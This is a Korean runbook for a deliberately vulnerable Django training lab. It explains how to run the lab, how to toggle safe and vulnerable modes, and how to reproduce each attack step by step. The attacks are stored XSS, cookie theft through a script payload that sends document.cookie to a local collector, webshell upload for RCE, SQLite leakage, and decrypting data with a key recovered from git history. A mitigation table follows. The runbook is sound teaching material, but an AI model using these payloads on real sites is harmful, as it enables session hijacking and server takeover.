# 실행 · 취약점 테스트 · 안전 모드 가이드 (RUNBOOK)

제출 압축본(`db.sqlite3` 포함)을 기준으로 한 **실행 방법**, **취약점 테스트 절차(명령 포함)**,
**안전 모드 실행/재검증**을 정리한다.

> ⚠️ 교육용으로 일부러 취약하게 만든 환경이다. **로컬 PC / 로컬 VM 안에서만** 실행하고,
> 인터넷에 노출하지 않는다. 모든 데이터는 가상(`example.test`)이다.

---

## 0. 전제 / 환경

| 항목 | 값 |
|---|---|
| Python | 3.14 (최소 3.12) |
| Django | 5.2.19 |
| DB | SQLite (`db.sqlite3`, 압축본에 포함 — 테스트 데이터·계정 내장) |
| 관리자(Superuser) | `admin` / `admin1234` → `/admin/` |
| 운영자 데모 로그인 | `operator` / `operator123!` → `/operator/login/` |

**실행 모드**는 환경변수 `LAB_MODE` 하나로 갈린다.
- `LAB_MODE=safe` (환경변수 미설정 시 기본값) → 안전 모드
- `LAB_MODE=vulnerable` → 취약 모드

> 제출본에는 `.env` 파일이 포함돼 있고 `LAB_MODE=vulnerable` 로 설정돼 있다.
> 따라서 **압축을 풀고 그대로 실행하면 취약 모드로 뜬다.** 안전 모드로 보려면 §2 참고.
> (`.env` 의 `DJANGO_SECRET_KEY` 는 실제 비밀이 아니라 랩용 의도된 노출값이다.)

> **OS 참고**: 포털 화면·게시판·**저장형 XSS·세션 탈취**(A·B)는 Windows(PyCharm)에서도 확인된다.
> 단 **업로드 파일 실행(RCE)·웹셸·서버측 스크립트**(C·D·E)는 `.cgi`/`.sh` 의 shebang 실행에 의존하므로
> **Linux / VM** 에서 실행해야 한다.

---

## 1. 서버 실행 방법

압축본에 `db.sqlite3` 와 `.env` 가 들어 있어 **migrate/seed/설정 없이 바로 실행**된다
(포함된 `.env` 기준으로 **취약 모드**로 뜬다).

### Windows (PyCharm 터미널 / PowerShell)
```powershell
python -m venv .venv
.venv\Scripts\Activate.ps1
pip install -r requirements.txt
python manage.py runserver
```

### Linux / VM (bash)
```bash
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
python manage.py runserver
```

접속: <http://127.0.0.1:8000/>

| 기능 | 경로 |
|---|---|
| 포트폴리오 홈 | `/` |
| 소개 | `/about/` |
| 게시판 / 게시글 / 댓글 | `/board/` |
| 운영자 대시보드 (로그인) | `/operator/` (`/operator/login/`) |
| 프로필 사진 업로드 | `/uploads/avatar/` |
| Django 관리자 | `/admin/` |

---

## 2. 모드 전환 (안전 ↔ 취약)

제출본은 `.env` 로 **취약 모드**가 기본이다. 모드를 바꾸는 방법:

**A. `.env` 파일에서 바꾸기(가장 간단)** — `.env` 의 `LAB_MODE` 값을 `safe` 또는 `vulnerable` 로 수정 후 재실행.

**B. 환경변수로 일시 덮어쓰기**

Windows (PowerShell):
```powershell
$env:LAB_MODE="safe"; python manage.py runserver        # 안전 모드
$env:LAB_MODE="vulnerable"; python manage.py runserver  # 취약 모드
```
Linux / VM (bash):
```bash
LAB_MODE=safe python manage.py runserver
LAB_MODE=vulnerable python manage.py runserver
```

현재 적용된 모드/플래그 확인:
```bash
python manage.py lab_status
```

> Linux/VM 에서 `bash scripts/run_web.sh` 로 띄우면 취약 모드일 때 `.env` 파일을
> `chmod 000` 으로 잠가, 뒤의 웹셸(C)이 `.env` 내용을 읽지 못하게 한다.

---

## 3. 취약점 테스트 (단계별)

각 단계는 **취약 모드**에서 수행한다. 안전 모드에서 어떻게 막히는지는 §4 참고.

### A. 저장형 XSS (댓글)  — Windows/VM 공통
1. 취약 모드로 서버 실행.
2. 브라우저로 `/board/` → 공지 글을 연다. (시드에 `임*훈` 의 세션탈취 댓글이 이미 있어 글을 여는 것만으로 동작한다.)
3. 직접 재현하려면 댓글 폼에 `attack/01_xss_alert.txt` 의 payload 를 붙여 등록:
   ```
   <script>alert('xss')</script>
   ```
4. 글을 다시 열면 스크립트가 **실행**된다(알림창).
- **원인**: 취약 모드는 댓글을 `{{ body|safe }}` 로 원문 출력(`LAB_COMMENTS_RENDER_SAFE=True`).

### B. 세션 탈취 (XSS + HttpOnly off + 공격자 수집기)  — Windows/VM 공통
전제: 취약 모드(`SESSION_COOKIE_HTTPONLY=False`).
1. **공격자 수집기**를 별도 터미널에서 띄운다(기본 9000 포트):
   ```bash
   python scripts/attacker_collector.py 9000
   ```
2. 아래 payload 를 댓글로 등록한다(로컬 테스트는 주소를 `127.0.0.1:9000` 로):
   ```
   <script>new Image().src='http://127.0.0.1:9000/?c='+encodeURIComponent(document.cookie)</script>
   ```
   (참고: `attack/xss_session_theft.txt`)
3. **운영자로 로그인된 브라우저**로 그 글을 열면, `document.cookie` 가 수집기로 전송된다
   → 수집기 콘솔과 `attacker_loot.log` 에 `sessionid=Y` 로 기록.
4. 공격자가 그 `sessionid` 를 자기 브라우저에 심고 `/operator/` 에 접근하면 **로그인 없이 운영자**로 열린다:
   ```js
   document.cookie = "sessionid=<탈취한 값>; path=/"
   ```
- **증거**: `attacker_loot.log`.

### C. 프로필 사진 업로드 → 서버측 실행(RCE)  — **Linux / VM**, 취약 모드
1. 운영자 로그인: `/operator/login/` (`operator` / `operator123!`).
2. `/uploads/avatar/` 에서 `example_payload/webshell.cgi` 를 업로드(취약 모드는 확장자/내용 검사 없음).
   - 시드에 이미 `webshell.cgi` 가 배치돼 있어 바로 3번으로 가도 된다.
3. 업로드된 **그 주소**에 접근하면 Django 가 파일 자신을 실행한다:
   <http://127.0.0.1:8000/media/avatars/webshell.cgi>
4. 뜬 폼에 명령을 입력해 서버측 실행을 확인:
   ```
   whoami ; id ; hostname
   ```
- **증거**: `shared/uploads/_evidence/exec_access.log` 의 `GET` / `EXEC` 라인.

### D. DB 파일 유출 (SQLite = 파일 하나)  — **Linux / VM**
RCE(C)로 서버 파일에 접근할 수 있으면 DB 파일 전체가 노출된다. 웹셸 폼 또는 직접 실행:
```bash
python scripts/leak_demo.py
```
웹셸 폼(C)에서 직접 읽기:
```
python3 -c "import sqlite3,os; print(sqlite3.connect(os.environ['LAB_LEAK_DB_NAME']).execute('select name,lab_plaintext_password from demo_records_democustomer').fetchall())"
```
- 민감 필드(연락 메모·비밀번호)는 **암호문**(`gAAAA...`)으로만 보인다 — 평문은 §E 의 키가 있어야 한다.
- **증거**: `shared/uploads/_evidence/leak_scope_*.txt`.
- 웹셸의 환경에는 비밀이 없다 — `printenv` 로 `DJANGO_SECRET_KEY` 등이 안 나온다(실행기가 최소 환경변수만 전달).
- `.env` **파일 잠금**(`cat .env` → Permission denied)은 `bash scripts/run_web.sh` 로 띄운 취약 모드에서 적용된다
  (그 스크립트가 기동 시 `.env` 를 `chmod 000`). 단순 `runserver` 로 띄우면 파일 잠금은 없고 환경변수 차단만 적용된다.

### E. Git 이력 → DB 암호화 키 → 민감 데이터 복호화(플래그)  — **Linux / VM**
1. 실습용 Git 이력 생성(1회):
   ```bash
   bash scripts/create_lab_git_history.sh /tmp/git_exposure_demo
   ```
2. 과거 커밋에서 암호화 키를 찾는다:
   ```bash
   git -C /tmp/git_exposure_demo log -p -- deploy/settings.py | grep -n LAB_DB_ENC_KEY
   ```
3. 찾은 키로 DB 암호문을 복호화한다:
   ```bash
   python scripts/db_key_demo.py --key <2번에서 찾은 값>
   ```
4. `김민준` 고객의 비밀번호가 **플래그**로 복호화된다:
   ```
   flag{4lph4_m4l3_0h_ju$ung}
   ```
- **핵심**: 암호화를 해도(§D 암호문) **키를 Git 에 함께 커밋하면** 전부 복호화된다.
- **증거**: `shared/uploads/_evidence/db_decrypt_*.txt`.

---

## 4. 안전 모드 실행 / 재검증

안전 모드(`LAB_MODE=safe`, 기본)로 같은 절차를 반복하면 각 공격이 **어디서 막히는지** 확인된다.

```bash
# (환경변수를 지우거나 safe 로)  Windows:  Remove-Item Env:LAB_MODE
LAB_MODE=safe python manage.py runserver
python manage.py lab_status   # 플래그 값 확인
```

| 공격 | 안전 모드에서 차단되는 지점 | 관련 설정 |
|---|---|---|
| A 저장형 XSS | 댓글이 **이스케이프/정화**되어 `<script>` 가 텍스트로 표시 | `LAB_COMMENTS_RENDER_SAFE=False` + `board/sanitize.py` |
| B 세션 탈취 | `document.cookie` 에 `sessionid` 없음 → 수집 안 됨(`sessionid=N`) | `SESSION_COOKIE_HTTPONLY=True` |
| C 업로드 실행 | 확장자 화이트리스트/이미지 검증에서 **거부**, 접근 시 **소스만** 표시 | `LAB_UPLOAD_VALIDATE_IMAGE=True`, `LAB_RUN_UPLOADS=False` |
| D DB 유출 | RCE 경로가 막혀 파일 접근 자체가 차단 | (C 차단으로 연쇄 차단) |
| E 키 유출 복호화 | 키 **교체(rotate)+재암호화** 시 과거 키로 복호화 실패 | `LAB_DB_ENC_KEY` 재발급 |

---

## 5. 초기 상태로 되돌리기

이 제출본에는 **초기 데이터가 들어간 `db.sqlite3`** (+ `shared/uploads` 의 시드 산출물)이
포함돼 있다. 따라서 **zip 을 새 폴더에 다시 풀고 실행하면 그 자체가 초기 상태**다 —
별도 초기화 절차가 필요 없다. (`임*훈` 세션탈취 댓글, 운영자 아바타, 플래그 비밀번호 모두 포함된 상태)

현재 모드/플래그만 확인하려면:
```bash
python manage.py lab_status
```

---

## 6. 참고 문서
- 구성/공격 전제: [docs/ARCHITECTURE.md](ARCHITECTURE.md)
- 공격 절차 상세: [docs/DEMO.md](DEMO.md)
- 조사(포렌식) 절차: [docs/INVESTIGATION.md](INVESTIGATION.md)
- 취약/수정 비교: [docs/VULN_FIX_COMPARISON.md](VULN_FIX_COMPARISON.md)
